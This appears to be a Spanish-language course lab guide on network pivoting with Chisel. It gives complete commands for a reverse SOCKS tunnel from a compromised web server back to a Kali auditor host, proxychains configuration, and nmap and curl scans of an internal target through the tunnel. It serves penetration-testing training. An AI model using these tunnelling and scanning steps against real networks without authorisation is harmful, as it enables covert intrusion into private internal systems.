# UD3. Hacking de redes y servicios - Pivoting con Chisel

Este repositorio contiene la guía práctica para realizar técnicas de **pivoting** utilizando **Chisel**, una herramienta escrita en Go que permite crear túneles TCP/UDP rápidos y seguros.

## 1. ¿Para qué usamos Chisel?

Imagina que ganamos acceso a una máquina dentro de una organización. Normalmente, dicha máquina está conectada a una red privada, protegida por NAT y cortafuegos a la que sólo se puede acceder desde dentro.

Usamos el equipo comprometido como **pivot** para movernos a la red interna. Chisel es ideal para esto porque:

* Es un único ejecutable (cliente y servidor).
* Las conexiones van cifradas mediante SSH.
* Permite crear servidores **SOCKS5**.
* No dependemos de tener un servicio SSH instalado en la víctima.

## 2. Nuestro Escenario

* **Auditor (Kali):** `192.168.56.30` (IP en la red de gestión/WAN).
* **Pivot (Servidor Web):** * Interfaz WAN: `192.168.56.40`
* Interfaz LAN: `192.168.57.40`


* **Server (Target Interno):** `192.168.57.230` (Solo accesible desde la LAN).

---

## 3. Configuración del Túnel (Reverse SOCKS)

En este escenario, el Auditor no puede conectar directamente al Pivot en la red interna, pero el Pivot tiene salida. Usaremos el modo **Reverse**.

### Paso 1: En la máquina del Auditor (Kali)

Iniciamos Chisel en modo servidor, permitiendo túneles reversos por el puerto 9999.

```bash
./chisel server -p 9999 --reverse -v

```

### Paso 2: En la máquina Pivot

Conectamos el cliente al Auditor y establecemos el proxy SOCKS reverso.

```bash
./chisel client 192.168.56.30:9999 R:socks

```

* `R:socks`: Indica al servidor (Auditor) que abra un puerto SOCKS (por defecto el **1080**) para túnelizar el tráfico hacia la red interna del Pivot.

---

## 4. Configuración de Proxychains

Para que nuestras herramientas de Kali (nmap, curl, etc.) usen el túnel, configuramos **Proxychains**.

1. Editamos el archivo de configuración:
```bash
sudo nano /etc/proxychains4.conf

```


2. Aseguramos que en la sección `[ProxyList]` al final del archivo, aparezca únicamente:
```text
socks5 127.0.0.1 1080

```


3. (Recomendado) Comenta la línea `proxy_dns` para evitar retardos innecesarios si vas a usar IPs directamente.

---

## 5. Explotación y Reconocimiento

Una vez levantado el túnel, anteponemos `proxychains` a nuestros comandos.

### Escaneo de puertos (Nmap)

> **Nota importante:** Nmap a través de proxies SOCKS no admite escaneos SYN (`-sS`) ni pings (`ICMP`). Debemos usar el **TCP Connect Scan**.

```bash
proxychains nmap -sT -Pn -v -n --max-parallelism 1 --max-rtt-timeout 5s 192.168.57.230

```

* `-sT`: Escaneo de conexión completa (necesario para el proxy).
* `-Pn`: No realizar ping previo.
* `--max-parallelism 1`: Evita saturar el túnel y obtener falsos positivos (Filtered).

### Acceso a servicios web internos

Podemos usar `curl` o configurar el navegador para usar el proxy SOCKS en `127.0.0.1:1080`.

```bash
proxychains curl http://192.168.57.230

```

---

## 6. Proceso de la petición (Resumen)

1. **Auditor:** Ejecutas `proxychains curl http://192.168.57.230`.
2. **Librería Proxychains:** Intercepta la petición y la redirige al puerto **1080** local.
3. **Chisel Server:** Recibe los datos en el 1080, los encapsula y los envía por el túnel (puerto 9999).
4. **Chisel Client (Pivot):** Recibe los datos, desempaqueta y realiza la petición real a la IP `192.168.57.230:80`.
5. **Respuesta:** El camino se realiza a la inversa hasta el terminal del Auditor.



